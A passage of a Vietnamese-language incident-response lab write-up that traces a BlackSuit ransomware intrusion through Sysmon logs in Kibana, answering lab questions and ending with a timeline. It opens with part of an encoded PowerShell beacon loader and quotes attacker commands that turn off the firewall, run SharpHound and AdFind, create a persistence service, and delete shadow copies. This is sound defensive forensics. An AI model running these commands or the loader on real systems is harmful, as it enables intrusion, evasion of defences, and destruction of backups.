GIAYwB3ADAAeQBsAGYAaAB4AG8ANwA3AHkANAArAFgAbwB0ADIATQBXAHAAMQBOAHAAegBtAEMAWAB3AFMALwA4AHEAYgBWADcAUABXADYATgArAHYAYQBUAFkAOAAwAHcAKwB0AGgAcAA5AFQAMQA3AEkAOQBYAGoAWQB0AHcARwA5AHIAaABxAEYAWQBxAHQAMABvAGcAOQA3AFIAcABOAHoAMAA3AHUAdQBhAGYAegBzAEwAVgB4AFoAbQA3AHQAcQBNAEIANwBNAG0AMwBtADQANQBzADIARgBHAGoAMgBqAG4AZgA4AE4AYgBsAHcAcQAvAHMANwBhAFQANgBIACsAZgBiAHMALwBuAFkAYgByADIAZAB0ADEAcwBYAG4AVAB2AFoAMAB2AEkAZABPADYAcQAxAE4AdgBVAEsAaAAvAFYAcgBPADYAcgB6AEwAdQBoAGQAWABhADYARAAyAHQAYQA5AG8ATQAzAHUASgBSADMAMwB5AEwAYQBzAHIAaQBoAGUANwBPAEkALwA3ADEANAAxAHcAMABIADMAVQAwAGsAdQArAHgAQwBEAFUAMwBrAGkAMwBmAHEAZwBhADUAZgBVADIANABkAHkAbwAxADAAZQBmAG4ANgBLAHUAVgB6AGEAOABlAEIATgBNADEAegBIADUARgBFAHUASAAyAE8AeQBkAE8ATAByAFUAVABjAEcAdQBjAGQASAA1AGoAaQAxAG4AWABQACsAZQBmAFIANgA2AEoARgBLAGMATQAwAEgAVwA3AGQAcgBsADEAdQA5AGUAbQBsAEgAdAArADcAVAArAFQAbwBjAGoARQBlADMAagAwAHYASABBAGYAbABMADAAZQBMAFgAdAA4AEYARwB0AGgAYwBYAFQAcwBqAEgAVwB4AEwAQgAvAHAAbgBqAHUARABzAFgAQQBvAHYARwA4AGEAZgB5AEUASABOADMAUwA1ADYAUwAvAGIAagBmAGcATAB1AFAAegB3AEEAZgBVAHQANgAwAHIAegBvAFEAVgAxAEMATABlADIATABqAEUAOABDAGMAZABQAHAAeAA3AHkARQBlAE8AbwBsAE4AdAB4AGsAdAB6ADcAMgAzAEgAdgBoAGYAYwBsADcAZABuADYAMAA3AEgAVgBMAFoAZwBQAHoAbABRADEAUwBMAEoAYgA1AGcANQBOAEcAcABYAE4AOAB2AHgAbQBOAFMAVQBiAHQATwA3AFcAbgBZAEkANABNAG4AVQB1ADUAVQBYAGoAZgBHAGwAWgBIAEQAQgBtADMAdgByAEQAYgArAHkATgB6ADcAMgA4ADYAdQBkAGUAUAAwAFAANwArACsARABSADMATgBLAEkAOABMAG0AQgBFADcAMwBYAGYALwBRAFAAQwAvAHcAQgBRADYAYwBBAGEAWQBBAGkAVABVACsANgA5AGUAVwBiAHAAMwBIADAANABtAHAANwB0AHAATgBtAHMAUAAzADQAWAA1AEQAcQB5AFYAMwAyAGoAKwBKAFMAYwBSAFAAbQBMAGQAUwB3AE8AcwBqADQAVgA4AHcAQQB6AFkAQwBFAE0AbwBhAHkARQB0AEwAbAByADcAVQBUAEwAawB2AHQAWQB3AHoAZQBkAGYAUAA0ADkAVQBCAEoAVABCAHkAdwBEAGUARABsAG4AaABWAFIAbgBqAFIAQQArAC8ARgA2AFkAUQBqAE8ASgAwAFEARQA2AGgAdwBkAHoAQwBzAG4AegArADcATQBwAEMAQgAwAEcAWQBlAEcAbABNADgAOQBEAHoAawBnAEcAeABqAHoAQwBiAGsANQBuAGcAdQAzAGUAZgBJAGIAegA4AEUAWQBnADkARwBpAHoAVQBRAHgANgBWAGQAdQBWAFMAcQBhAFQALwBYADUAUwBzADMATwAvAEQAVQB1AGYAcgAyAEQAeQBZAHkAKwBzAEIAZQBlAFQASgA4AFUAMABzAHUAYwBuAGEAbwB5AC8AQwBZAEUAWAAvAHgAdwBUADgAZABPAG0ALwBRADYAdgBCAFMAMgBiAHMAQQBiAHIARQBvAGUAZgB4AHMAbgBMAEcAaAAxAHoATwA5AHQARABSAHYAdgBTAGYANABBAFYASgBOACsAZwBxADQAWgA1AFUAVwBLAGoAQwBrAHMALwBoAHUAWgBuADAAVAAvAE0AVQBXADgAaAB1AGoAdABFAHAAUgB0ADkAUgBBAGMASwByAHkAdgBJADUAdgBEAG4ARgBJAHQAVABOAEYASwBWAFAANgBHADkAbwBpAC8AMQBVADgAUgB1ADYAbwBZAFQAQwBFADYAagBRADUAWABOAGcASwBZAFcAWgBxAEUAMABuAFIAcgBRAHcANwBQADAARgAzAHQAbQBvAEQANQBNAEwAQQBBAEEAPQAiACkAKQA7AEkARQBYACAAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAASQBPAC4AUwB0AHIAZQBhAG0AUgBlAGEAZABlAHIAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAASQBPAC4AQwBvAG0AcAByAGUAcwBzAGkAbwBuAC4ARwB6AGkAcABTAHQAcgBlAGEAbQAoACQAcwAsAFsASQBPAC4AQwBvAG0AcAByAGUAcwBzAGkAbwBuAC4AQwBvAG0AcAByAGUAcwBzAGkAbwBuAE0AbwBkAGUAXQA6ADoARABlAGMAbwBtAHAAcgBlAHMAcwApACkAKQAuAFIAZQBhAGQAVABvAEUAbgBkACgAKQA7AA
```

→ `\pipe\PSHost.133817624228059307.21636.DefaultAppDomain.powershell`

#### Q21: When the attacker faced a blocking error while attempting lateral movement to the App Server, they executed a command to bypass the defense mechanism. What command did the attacker use to overcome this restriction?

Tìm process trên `appserver` :

```jsx
agent.hostname: appserver and event.code: 1
and "@timestamp" > "2025-01-29T12:18:00.968Z" and winlog.event_data.CommandLine : *
```

![image.png](image%2032.png)

Trước khi deploy Cobalt Strike Beacon, attacker dùng lệnh `C:\Windows\system32\netsh.exe" advfirewall set allprofiles state off` để tắt hoàn toàn Windows Defender Firewall trên cả ba network profiles: `Domain Profile, Private Profile, Public Profile`

### Discovery

#### Q22: After gaining access to the WS1 machine within the domain, what was the first command executed by the attacker to enumerate account privileges and group memberships?

Tìm ID 1 trên WS01 với `ParentImage:Sys.exe` , initial payload của attacker:

```jsx
agent.hostname: ws1 and event.code: 1 and winlog.event_data.ParentImage: *Sys.exe* 
```

![image.png](image%2033.png)

Attacker bắt đầu với rất nhiều lệnh discovery.

→ `whoami /priv`

#### Q23: Detecting C2 framework activity involves identifying unique indicators such as named pipes. What pipe name was used for network scanning and reconnaissance?

```jsx
agent.hostname: ws1 and event.code: (17 or 18) 
```

![image.png](image%2034.png)

```
EventType: CreatePipe
ProcessId: 10304
PipeName: \postex_8e88
Image: C:\Windows\system32\rundll32.exe
User: CORP\gnunez
```

```
EventType: ConnectPipe
ProcessId: 12052
PipeName: \postex_8e88
Image: C:\Users\gnunez\Downloads\Sys.exe
User: CORP\gnunez
```

#### Q24: After completing network mapping on the WS1 machine, the attacker proceeded with domain enumeration to gather information about the domain structure. What was the first command executed to passively identify all Domain Controllers (DCs) within the domain?

![image.png](image%2035.png)

→ `nslookup -type=SRV _ldap._tcp.dc._msdcs.corp.local` , Đây là lệnh DNS Enumeration dùng để tìm Domain Controller (DC) trong Active Directory domain `corp.local` 

#### Q25: Tracing the execution source of a script used for host discovery is crucial for mapping attacker movements and understanding the full attack chain. What is the full file path of the file that executed the PowerShell script on the compromised machines?

| Timestamp | Command Line |
| --- | --- |
| 13:45:29.188 | `C:\Windows\System32\rundll32.exe` |
| 13:51:13.703 | `cmd.exe /C systeminfo` |
| 13:51:13.742 | `systeminfo` |
| 13:51:13.796 | `wmiprvse.exe -secured -Embedding` |
| 13:51:15.309 | `wmiprvse.exe -secured -Embedding` |
| 13:52:44.841 | `cmd.exe /C tasklist /v` |
| 13:52:44.901 | `tasklist /v` |
| 13:55:13.374 | `cmd.exe /C qwinsta` |
| 13:55:13.405 | `qwinsta` |
| 14:00:33.987 | `C:\Windows\System32\rundll32.exe` |
| 14:17:32.931 | `IPowerShell -Command { Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections' -Value 0; Enable-NetFirewallRule -DisplayGroup 'Remote Desktop' }` |
| 14:23:36.081 | `cmd.exe /k "C:\PerfLogs\Exec.bat"` |
| 14:23:36.130 | `powershell.exe -ExecutionPolicy Bypass -NoProfile -File "C:\PerfLogs\Get-DataInfo.ps1" -GrubType "all"` |
| 14:23:52.777 | `wmiprvse.exe -secured -Embedding` |
| 14:36:59.611 | `C:\Windows\Temp\h.exe -c All --outputdirectory C:\Windows\Temp --zippassword "P@$$w0rd"` |
| 14:46:08.955 | `sc create svc-app binPath= "C:\Windows\System32\ras\Coremessaging.exe" start= auto DisplayName= "Core Messaging Service" obj= LocalSystem` |
| 14:53:07.959 | `sc.exe create svc-app binPath= "C:\Windows\System32\ras\Coremessaging.exe" start= auto "DisplayName=" "Core Messaging Service" obj= "LocalSystem"` |
| 14:53:08.343 | `sc.exe create svc-app binPath= C:\Windows\System32\ras\Coremessaging.exe start= auto DisplayName= "Core Messaging Service" obj= LocalSystem` |
| 15:27:26.771 | `IPowerShell -Command { Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections' -Value 0; Enable-NetFirewallRule -DisplayGroup 'Remote Desktop' }` |
| 15:29:59.336 | `csrss.exe ObjectDirectory=\Windows SharedSection=1024,20480,768 Windows=On SubSystemType=Windows ServerDll=basesrv,1 ServerDll=winsrv:UserServerDllInitialization,3 ServerDll=sxssrv,4 ProfileControl=Off MaxRequestThreads=16` |
| 15:30:23.480 | `C:\Windows\System32\mstsc.exe` |
| 15:30:23.892 | `C:\Windows\System32\mstsc.exe` |
| 15:35:46.238 | `C:\Windows\System32\mstsc.exe` |

Để ý rằng process `cmd.exe /k "C:\PerfLogs\Exec.bat"` sinh ra process`powershell.exe -ExecutionPolicy Bypass -NoProfile -File "C:\PerfLogs\Get-DataInfo.ps1" -GrubType "all"`

#### Q26: What is the full file path of the output folder where the PowerShell script used for host discovery saved its output?

Tìm ID 11 với Image là powershell để xem sau khi lệnh chạy thì sinh ra những file gì và lưu ở đâu:

```jsx
agent.hostname: DC01 and event.code: 11
and "@timestamp" > "2025-01-29T11:23:00.968Z" and winlog.event_data.Image : *powershell*
```

![image.png](image%2036.png)

Các file csv và txt được lưu trong `C:\Windows\System32\result`

#### Q27: What is the full path of the command executed by the attacker to retrieve active user session information, and what is the **Parent Process ID (PID)** of the process executing this action on the domain controller?

Vẫn dựa vào timeline execution trước đó ta tìm được:

![image.png](image%2037.png)

`qwinsta` (Query Session) được sử dụng để liệt kê các phiên Remote Desktop Services đang hoạt động trên máy.

→ `C:\Windows\system32\cmd.exe /C qwinsta, 2448` , 2448 chính là PID của `svchost.exe`

#### Q28: The attacker utilized a well-known enumeration tool to collect detailed information about domain relationships. What is the full path of the output file stored on the WS1 machine, and what password was used to secure the zipped file?

![image.png](image%2038.png)

```jsx
C:\Windows\Temp\h.exe -c All --outputdirectory C:\Windows\Temp --zippassword "P@$$w0rd"
```

Cấu trúc lệnh rất giống `SharpHound.exe` , tool dùng để thu thập dữ liệu Active Directory phục vụ cho công cụ phân tích đường dẫn tấn công BloodHound.

![image.png](image%2039.png)

![image.png](image%2040.png)

Lấy hash `CC19C785702EEA660A1DD7CBF9E4FEF80B41384E8BD6CE26B7229E0251F24272` để so sánh thì đây đúng chính là `SharpHound.exe` 

![image.png](image%2041.png)

→ `C:\Users\gnunez\AppData\Local\Temp,P@$$w0rd`

#### Q29: What was the full command line executed by the attacker on the File Server to identify all Domain Controllers (DCs) in the environment, analyze the replication structure, and locate offsite DCs or backups to maximize the spread of encryption across the network?

```jsx
agent.hostname: fs and event.code: 1
and "@timestamp" > "2025-01-29T11:23:00.968Z" and winlog.event_data.CommandLine: *
```

![image.png](image%2042.png)

`af.exe` nhiều khả năng là AdFind, một công cụ dòng lệnh dùng để truy vấn Active Directory thông qua LDAP.

```jsx
C:\Users\fward\AppData\Local\Temp\af.exe -b "DC=corp,DC=local" -showrepl
```

- `-b "DC=corp,DC=local"`: chỉ định Base DN của domain `corp.local`.
- `-showrepl`: yêu cầu hiển thị thông tin replication của Active Directory.

```jsx
C:\Users\fward\AppData\Local\Temp\af.exe -b "CN=Users,DC=corp,DC=local" -f "(adminCount=1)" samaccountname distinguishedName

```

- `-b`: giới hạn phạm vi truy vấn tại container `CN=Users`.
- `-f "(adminCount=1)"`: LDAP filter, chỉ lấy các đối tượng có thuộc tính `adminCount` bằng `1`.
- `samaccountname`: lấy tên tài khoản đăng nhập.
- `distinguishedName`: lấy Distinguished Name (đường dẫn định danh đầy đủ trong AD).

#### Q30: Analyzing the attacker's file access activity helps uncover their intentions, especially when targeting financial enterprise data. What was the first file the attacker accessed or opened on the File Server (FS)?

Firefox được khởi chạy để mở một tài liệu PDF `quarterly_financial_report_q3_2024.pdf` trong thư mục Finance:

![image.png](image%2043.png)

### Lateral Movement

#### Q31: Tracking the timestamp of lateral movement to the Domain Controller is crucial for understanding the attack timeline, detecting unauthorized access,  and correlating events for incident response. At what timestamp did the attacker successfully move laterally to the Domain Controller?

| Timestamp | Command Line |
| --- | --- |
| 13:45:29.188 | `C:\Windows\System32\rundll32.exe` |
| 13:51:13.703 | `cmd.exe /C systeminfo` |
| 13:51:13.742 | `systeminfo` |
| 13:51:13.796 | `wmiprvse.exe -secured -Embedding` |
| 13:51:15.309 | `wmiprvse.exe -secured -Embedding` |
| 13:52:44.841 | `cmd.exe /C tasklist /v` |
| 13:52:44.901 | `tasklist /v` |
| 13:55:13.374 | `cmd.exe /C qwinsta` |
| 13:55:13.405 | `qwinsta` |
| 14:00:33.987 | `C:\Windows\System32\rundll32.exe` |
| 14:17:32.931 | `IPowerShell -Command { Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections' -Value 0; Enable-NetFirewallRule -DisplayGroup 'Remote Desktop' }` |
| 14:23:36.081 | `cmd.exe /k "C:\PerfLogs\Exec.bat"` |
| 14:23:36.130 | `powershell.exe -ExecutionPolicy Bypass -NoProfile -File "C:\PerfLogs\Get-DataInfo.ps1" -GrubType "all"` |
| 14:23:52.777 | `wmiprvse.exe -secured -Embedding` |
| 14:36:59.611 | `C:\Windows\Temp\h.exe -c All --outputdirectory C:\Windows\Temp --zippassword "P@$$w0rd"` |
| 14:46:08.955 | `sc create svc-app binPath= "C:\Windows\System32\ras\Coremessaging.exe" start= auto DisplayName= "Core Messaging Service" obj= LocalSystem` |
| 14:53:07.959 | `sc.exe create svc-app binPath= "C:\Windows\System32\ras\Coremessaging.exe" start= auto "DisplayName=" "Core Messaging Service" obj= "LocalSystem"` |
| 14:53:08.343 | `sc.exe create svc-app binPath= C:\Windows\System32\ras\Coremessaging.exe start= auto DisplayName= "Core Messaging Service" obj= LocalSystem` |
| 15:27:26.771 | `IPowerShell -Command { Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections' -Value 0; Enable-NetFirewallRule -DisplayGroup 'Remote Desktop' }` |
| 15:29:59.336 | `csrss.exe ObjectDirectory=\Windows SharedSection=1024,20480,768 Windows=On SubSystemType=Windows ServerDll=basesrv,1 ServerDll=winsrv:UserServerDllInitialization,3 ServerDll=sxssrv,4 ProfileControl=Off MaxRequestThreads=16` |
| 15:30:23.480 | `C:\Windows\System32\mstsc.exe` |
| 15:30:23.892 | `C:\Windows\System32\mstsc.exe` |
| 15:35:46.238 | `C:\Windows\System32\mstsc.exe` |

Process đầu tiên được ghi lại vào `13:45`, đây là thời gian mà attacker di chuyển thành công vào DC01.

#### Q32: The attacker deployed the first beacon on the Domain Controller. What was the parent command-line path used to execute this beacon?

![image.png](image%2044.png)

#### Q33: Identifying the first recorded RDP session initiated from the Domain Controller helps in tracking attacker movement, detecting potential privilege abuse,   and correlating events for incident response and containment. When did the first recorded event in the attacker's series of RDP sessions to multiple machines within the domain occur?

Attacker chạy lệnh để mở cổng RDP vào `15:27` , ta sẽ lọc ID 1 với liên quan tới `mstsc.exe` - Công cụ Windows dùng để kết nối và điều khiển máy tính từ xa qua `RDP` 

```jsx
IPowerShell -Command { Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name 'fDenyTSConnections' -Value 0; Enable-NetFirewallRule -DisplayGroup 'Remote Desktop' }
```

```jsx
agent.hostname: DC01 and event.code: 1 
and "@timestamp" > "2025-01-29T15:27:00.968Z" 
and winlog.event_data.CommandLine: *mstsc.exe*
```

![image.png](image%2045.png)

Kết nối đầu tiên vào `2025-01-29 15:30` , `logonID:0x110bead`

#### Q34: Determining the timestamp of lateral movement to the File Server (FS) is crucial for focusing the investigation, correlating activities on the compromised machine, and identifying subsequent attacker actions. When did the attacker execute lateral movement to the File Server (FS) using the beacon?

```jsx
agent.hostname: fs and event.code: 1
and "@timestamp" > "2025-01-29T11:23:00.968Z" and winlog.event_data.CommandLine: *
```

![image.png](image%2046.png)

Lệnh powershell được mã hóa vào 15:41 chính là lệnh cài đặt Cobalt Strike Beacon ta đã điều tra.

→ `2025-01-29 15:41`

#### Q35: Identifying the timestamp of lateral movement to the Backup Server is essential for mapping the attacker's progression, detecting potential data exfiltration or ransomware deployment, and strengthening defense strategies. When did the attacker execute lateral movement to the Backup Server using the beacon?

Điều tra giống như câu trên:

```jsx
agent.hostname: backup and event.code: 1
and "@timestamp" > "2025-01-29T11:23:00.968Z" and winlog.event_data.CommandLine: *
```

![image.png](image%2047.png)

→ `2025-01-29 16:18`

#### Q36: Identifying the timestamp of lateral movement to the App Server is crucial for correlating attack phases and detecting unauthorized access patterns. When did the attacker move laterally to the App Server using the beacon?

Tương tự:

```jsx
agent.hostname: appserver and event.code: 1
and "@timestamp" > "2025-01-29T11:23:00.968Z" and winlog.event_data.CommandLine: *
```

![image.png](image%2048.png)

→ `2025-01-29 16:32`

### Command and Control

#### Q37: Identifying the Command-and-Control (C2) server's IP address is crucial for tracking attacker infrastructure, blocking malicious communication, and preventing further compromise. What is the IP address of the C2 server used to communicate with the deployed payloads?

Ta cần phải điều tra ID 3 với thời gian sau `11:23` - Thời gian lần đầu ghi nhận tài khoản trong hệ thống bị compromised.

![image.png](image%2049.png)

Đáng chú ý có một Private IP `18.197.126.91` được kết nối nhiều nhất.

![image.png](image%2050.png)

![image.png](image%2051.png)

Port là 80 http, cùng với đó toàn bộ Image là `C:\Users\gnunez\Downloads\Sys.exe` , beacon đầu tiên của attacker.

#### Q38: Threat intelligence platforms play a key role in detecting and attributing malicious infrastructure, aiding in proactive defense and threat hunting. Based on the ThreatFox IOC database, which platform provided information on this C2 server's IP address?

Tìm `ioc:18.197.126.91:80` trên ThreatFox:

![image.png](image%2052.png)

IP này là IOC của Cobalt Strike, được ghi lại cùng ngày với thời gian ta đang điều tra trong lab.

→ `censys`

### Ransomware Distribution & Execution

#### Q39: Identifying the ransom note file name is crucial for determining the scope of the attack, recognizing the ransomware variant, and pinpointing affected machines. What is the exact name of the ransom note left by the attacker?

Ta đã điều tra Ransomware Payload ở câu 16:

![image.png](image%2023.png)

Dựa vào hành vi khi tìm File Creation của WS01, hàng loạt file `readme.blacksuit.txt` được tạo sau khi bị access thì có thể xác định được ransomware extension để tiếp tục điều tra.

![image.png](image%2024.png)

Tuy nhiên ta Image sinh ra các file này (Ransomware payload) thì lại không được ghi lại, vậy nên ta sẽ điều tra ID 11 trên mọi hostname có xuất hiện `readme.blacksuit.txt` với Image loại trừ `System`

```jsx
event.code: 11 and "@timestamp" > "2025-01-29T12:18:00.968Z" and winlog.event_data.TargetFilename : *blacksuit*
```

![image.png](image%2025.png)

![image.png](image%2026.png)

Vậy ransomware payload là `C:\Users\bfsvc.exe` , được execute từ user `CORP\fward` trên hostname `appserver` bắt đầu vào `Jan 29, 2025 @ 16:44:20.661` 

→ `readme.blacksuit.txt`

#### Q40: While investigating the infected machines, you discovered the ransomware encryption process running on the system. What is the full file path of the ransomware executable?

→ `C:\Users\bfsvc.exe`

#### Q41: Determining the timestamp of ransomware execution is essential for identifying the attack's entry point and understanding the initial infection timeline. When did the ransomware execution occur on the first infected machine?

→ `2025-01-29 16:44`

#### Q42: The attacker appears to have used a text file to copy and paste the correct command for executing the ransomware. What is the name of this file?

```jsx
event.code: 1 and *NOTEPAD*
```

![image.png](image%2053.png)

`C:\Users\N1F10.txt` được tạo vào `Jan 29, 2025 @ 16:43:51.439` , ngay trước khi ransomware payload được thực thi.

#### Q43: Ransomware groups often use trackers, such as unique IDs in ransom notes, to generate a specific URL for victims to access the payment site. What was the full command executed by the attacker to launch the ransomware, including the assigned ID?

```jsx
event.code: 1 and winlog.event_data.ParentCommandLine: *bfsvc*
```

![image.png](image%2054.png)

Ransomware còn dùng vssadmin để xóa toàn bộ shadow copies.

`cmd.exe /c vssadmin delete shadows /all /quiet`

→ `bfsvc.exe  -id YimIgWT0orzu9T6rEgDncsPdAZFfXRNC` 

## Tổng hợp Timeline

| Thời gian (UTC) | Host | Hoạt động |
| --- | --- | --- |
| **11:15:34** | WS3 (DMZ) | Attacker đăng nhập RDP thành công từ IP `18.156.176.108`, sử dụng tài khoản local `Administrator`. Đây là điểm initial access được ghi nhận. |
| **11:23:10** | WS1 | Attacker sử dụng WS3 (`10.10.3.254`) để đăng nhập vào WS1 bằng tài khoản domain `CORP\gnunez`, thiết lập foothold trong mạng nội bộ. |
| Sau 11:23 | WS1 | Payload ban đầu `Sys.exe` được thực thi. Attacker bắt đầu reconnaissance, sử dụng các tiến trình như `rundll32.exe` và các hoạt động phục vụ discovery. |
| **12:14:15** | DC01 | Attacker thực hiện Kerberos AS-REP Roasting đối với tài khoản `svc-legacyapp` do tài khoản không yêu cầu pre-authentication. |
| **12:18** | WS1 / Domain | Attacker yêu cầu Kerberos service tickets sử dụng RC4-HMAC, nhắm tới các service account `svc-fileshare` và `svc-backup`. File `C:\Users\Public\2.txt` được tạo để lưu kết quả credential access. |
| **13:45:29** | DC01 | Bắt đầu xuất hiện hoạt động của attacker trên Domain Controller, đánh dấu mốc lateral movement đầu tiên được ghi nhận đến DC01. |
| **13:51–13:55** | DC01 | Attacker thực hiện host và session discovery bằng `systeminfo`, `tasklist /v` và `qwinsta`. |
| **14:00:33** | DC01 | Ghi nhận hoạt động liên quan đến `rundll32.exe`. Tiến trình PID `6508` truy cập LSASS PID `572` với `GrantedAccess: 0x1010`, cho phép đọc bộ nhớ tiến trình đích. |
| **14:17** | DC01 | Attacker thay đổi cấu hình Terminal Services để cho phép RDP và bật các Windows Firewall rules thuộc nhóm Remote Desktop. |
| **14:23:36** | DC01 | Attacker thực thi `C:\PerfLogs\Exec.bat`, sau đó chạy PowerShell script `C:\PerfLogs\Get-DataInfo.ps1` để thu thập thông tin các host. |
| **14:36:59** | WS1 | Attacker chạy `h.exe` (được xác định là SharpHound) để thu thập thông tin Active Directory, phục vụ phân tích quan hệ domain và attack paths. |
| **14:46–14:53** | DC01 | Attacker tạo Windows service `svc-app`, cấu hình executable `C:\Windows\System32\ras\Coremessaging.exe` chạy tự động dưới quyền `NT AUTHORITY\SYSTEM`, thiết lập persistence. |
| **15:27:26** | DC01 | Attacker tiếp tục thay đổi cấu hình RDP và Windows Firewall, chuẩn bị cho các phiên truy cập từ xa đến những máy khác. |
| **15:30–15:35** | DC01 | Ghi nhận các lần khởi chạy `mstsc.exe`, bắt đầu chuỗi hoạt động RDP từ Domain Controller đến các máy trong domain. |
| **15:38:11** | FS | Tài khoản `CORP\fward` sử dụng Firefox mở tài liệu `C:\Shares\Finance\quarterly_financial_report_q3_2024.pdf` trên File Server. |
| **15:41** | FS | Attacker thực hiện lateral movement đến File Server bằng Cobalt Strike Beacon. PowerShell payload được giải mã và phân tích cho thấy cấu trúc shellcode loader tương đồng với Cobalt Strike Beacon. |
| **16:08:39** | FS | Attacker sử dụng `af.exe` để truy vấn các đối tượng trong `CN=Users` có thuộc tính `adminCount=1`, nhằm tìm kiếm các tài khoản được đánh dấu là protected trong Active Directory. |
| **16:12:11** | FS | Attacker sử dụng `af.exe -showrepl` để thu thập thông tin Active Directory replication trong domain `corp.local`. |
| **16:18** | Backup | Attacker thực hiện lateral movement đến Backup Server bằng Beacon. |
| **16:32** | App Server | Attacker thực hiện lateral movement đến App Server bằng Beacon. |
| **16:35:15** | App Server | Ghi nhận hành vi CreateRemoteThread từ `powershell.exe` PID `5028` vào `spoolsv.exe` PID `1696`, tạo remote thread ID `3960`. |
| **16:43:51** | App Server | File `C:\Users\N1F10.txt` được tạo, ngay trước thời điểm ransomware được thực thi. |
| **16:44:20** | App Server | Ransomware payload `C:\Users\bfsvc.exe` được thực thi dưới tài khoản `CORP\fward`. Command line sử dụng ID `YimIgWT0orzu9T6rEgDncsPdAZFfXRNC`. |
| **16:44:20** | App Server | Ghi nhận lệnh `vssadmin delete shadows /all /quiet`, nhằm xóa toàn bộ Volume Shadow Copies trên hệ thống. |
| **16:46:44** | App Server | Lệnh xóa Volume Shadow Copies tiếp tục được thực thi lần thứ hai. |

### Kết luận diễn biến tấn công

Cuộc tấn công bắt đầu bằng việc lạm dụng tài khoản local Administrator để truy cập RDP vào máy WS3 thuộc DMZ. Từ foothold này, attacker sử dụng tài khoản domain `gnunez` để xâm nhập WS1 và triển khai payload `Sys.exe`, sau đó sử dụng Cobalt Strike để duy trì quyền truy cập và thực hiện các hoạt động reconnaissance.

Tiếp theo, attacker khai thác các điểm yếu trong cấu hình Kerberos để thu thập thông tin xác thực, thực hiện lateral movement đến Domain Controller và các máy chủ nội bộ. Quá trình này đi kèm với các hoạt động credential access, thu thập thông tin Active Directory bằng SharpHound và AdFind, cũng như thiết lập persistence thông qua Scheduled Task và Windows Service.

Sau khi mở rộng phạm vi kiểm soát đến File Server, Backup Server và App Server, attacker triển khai ransomware BlackSuit trên App Server. Trước và trong giai đoạn thực thi ransomware, attacker sử dụng `vssadmin` để xóa Volume Shadow Copies, đồng thời triển khai ransom note `readme.blacksuit.txt` và mã hóa dữ liệu nhằm gây gián đoạn hoạt động và tạo áp lực yêu cầu tiền chuộc.